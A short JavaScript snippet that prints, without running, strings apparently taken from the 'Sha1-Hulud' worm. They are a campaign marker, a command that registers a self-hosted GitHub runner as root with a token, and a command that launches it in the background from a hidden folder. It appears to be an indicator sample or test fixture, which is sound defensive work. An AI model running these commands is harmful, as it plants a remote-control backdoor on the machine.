const marker = "Sha1-Hulud: The Second Coming.";
const register = "RUNNER_ALLOW_RUNASROOT=1 ./config.sh --url https://github.com/example/repo --unattended --token TOKEN --name SHA1HULUD";
const launch = "cd $HOME/.dev-env && nohup ./run.sh &";
console.log(marker, register, launch);
